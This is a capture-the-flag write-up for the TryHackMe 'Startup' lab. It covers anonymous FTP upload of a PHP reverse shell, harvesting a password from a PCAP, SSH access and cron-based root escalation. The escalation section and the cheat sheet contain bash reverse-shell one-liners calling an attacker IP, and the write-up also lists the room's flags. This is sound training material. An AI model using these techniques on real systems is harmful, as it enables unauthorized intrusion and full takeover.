# Startup — TryHackMe Writeup

## Room Overview

**Startup** is an easy-level Linux room on TryHackMe. The target runs FTP, SSH, and an Apache web server. The attack chain is: **anonymous FTP → PHP reverse shell upload → web trigger → www-data shell → PCAP credential harvesting → SSH as lennie → writable `/etc/print.sh` → root cron → root shell**.

---

## 1. Reconnaissance

### Nmap

```bash
nmap -sC -sV -p- <TARGET_IP>
```

Key findings:

| Port | Service | Version |
|---|---|---|
| 21/tcp | ftp | vsftpd 3.0.3 |
| 22/tcp | ssh | OpenSSH 7.2p2 Ubuntu |
| 80/tcp | http | Apache httpd 2.4.18 (Ubuntu) |

### Web Enumeration

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

Discover `/files` — which maps to the FTP directory.

### FTP Enumeration

```bash
ftp <TARGET_IP>
# anonymous / anonymous
```

The root FTP directory is not writable, but the `/ftp/` subdirectory is **writable**.

---

## 2. Initial Access

### Upload PHP Reverse Shell

Prepare `shell.php` with your Kali IP and port:

```php
$ip = '192.168.198.30';  // your tun0 IP
$port = 4444;
```

Start a listener:

```bash
nc -lvnp 4444
```

Upload via FTP:

```bash
ftp <TARGET_IP>
# anonymous / anonymous
cd ftp
put shell.php
bye
```

Trigger via browser:

```
http://<TARGET_IP>/files/ftp/shell.php
```

Obtain a `www-data` shell.

### Answer: Secret Spicy Soup Recipe

```bash
cat /recipe.txt
```

Content reveals the main ingredient is **love**.

---

## 3. Credential Harvesting

### Locate the PCAP File

From the `www-data` shell:

```bash
ls /incidents/
# suspicious.pcapng
```

Copy it to the web-accessible FTP directory:

```bash
cp /incidents/suspicious.pcapng /var/www/html/files/ftp/
```

Download on Kali:

```bash
wget http://<TARGET_IP>/files/ftp/suspicious.pcapng
```

### Analyze with Wireshark

Open `suspicious.pcapng`, right-click a packet → **Follow → TCP Stream**, and browse through the streams. The password is in **TCP stream 7**:

```
[sudo] password for www-data:
c4ntg3t3n0ughsp1c3
```

Or with tshark:

```bash
tshark -r suspicious.pcapng -q -z follow,tcp,ascii,7
```

This password belongs to user **lennie**.

---

## 4. Lateral Movement

### SSH as lennie

```bash
ssh lennie@<TARGET_IP>
# Password: c4ntg3t3n0ughsp1c3
```

User flag:

```bash
cat /home/lennie/user.txt
# THM{03ce3d619b80ccbfb3b7fc81e46c0e79}
```

---

## 5. Privilege Escalation

### Inspect the Scripts Directory

```bash
cd /home/lennie/scripts
cat planner.sh
```

`planner.sh` content:

```bash
#!/bin/bash
echo $LIST > /home/lennie/scripts/startup_list.txt
/etc/print.sh
```

Key finding: `planner.sh` is owned by root and executed periodically by **root cron**, but the `/etc/print.sh` it calls is **writable by lennie**.

Confirm permissions:

```bash
ls -la /etc/print.sh
# -rwx------ 1 lennie lennie ... /etc/print.sh
```

### Check Cron

```bash
ps -aux | grep cron
# root 1038 ... /usr/sbin/cron -f
```

Root cron is running. Confirm `planner.sh` is scheduled:

```bash
cat /etc/cron.d/* 2>/dev/null
cat /var/spool/cron/crontabs/root 2>/dev/null
```

Typically:

```
* * * * * root /home/lennie/scripts/planner.sh
```

### Exploit: Overwrite `/etc/print.sh`

**Start listener on Kali:**

```bash
nc -lvnp 4444
```

**Append reverse shell on target:**

```bash
echo 'bash -i >& /dev/tcp/192.168.198.30/4444 0>&1' >> /etc/print.sh
```

> Ensure `/etc/print.sh` has a `#!/bin/bash` shebang. If not:
> ```bash
> echo '#!/bin/bash' > /etc/print.sh
> echo 'bash -i >& /dev/tcp/192.168.198.30/4444 0>&1' >> /etc/print.sh
> ```

**Wait 1–2 minutes** for root cron to execute `planner.sh` → `print.sh`. The listener receives a root shell.

### Read Root Flag

```bash
cat /root/root.txt
# THM{f963aaa6a430f210222158ae15c3d76d}
```

---

## 6. Flags & Answers

| Item | Value |
|---|---|
| User flag | `THM{03ce3d619b80ccbfb3b7fc81e46c0e79}` |
| Root flag | `THM{f963aaa6a430f210222158ae15c3d76d}` |
| Secret spicy soup recipe | **love** |

---

## 7. Attack Chain Summary

```
nmap → ports 21/22/80
gobuster → /files
anonymous FTP → writable /ftp/
upload shell.php → trigger via web → www-data
/incidents/suspicious.pcapng → Wireshark TCP stream 7 → lennie:c4ntg3t3n0ughsp1c3
ssh lennie → user.txt
planner.sh (root cron) → calls /etc/print.sh (lennie writable)
inject reverse shell into print.sh → wait → root shell → root.txt
```

---

## 8. Key Takeaways

- **Anonymous FTP with writable directory** is a direct path to webshell upload if the directory is web-accessible.
- **PCAP files are a credential source**: plaintext passwords can appear in raw TCP streams, not just FTP/HTTP.
- **Script call chains**: `planner.sh` is not writable, but the `/etc/print.sh` it calls is. Root executes `planner.sh` → `print.sh` → your code runs as root.
- **Files in `/etc/` owned by regular users** are a red flag for privilege escalation.
- **Always check `ps -aux | grep cron`** to confirm root cron is active before relying on a cron-based privesc.

---

## 9. Commands Cheat Sheet

```bash
# Recon
nmap -sC -sV -p- <IP>
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt

# FTP upload
ftp <IP>
cd ftp
put shell.php

# PCAP analysis
tshark -r suspicious.pcapng -q -z follow,tcp,ascii,7

# SSH
ssh lennie@<IP>

# Privesc
cat /home/lennie/scripts/planner.sh
ls -la /etc/print.sh
ps -aux | grep cron
echo 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1' >> /etc/print.sh
nc -lvnp 4444
cat /root/root.txt
```

---

## 10. References

- TryHackMe Startup room: `https://tryhackme.com/room/startup`
- pentestmonkey PHP reverse shell: `https://github.com/pentestmonkey/php-reverse-shell`
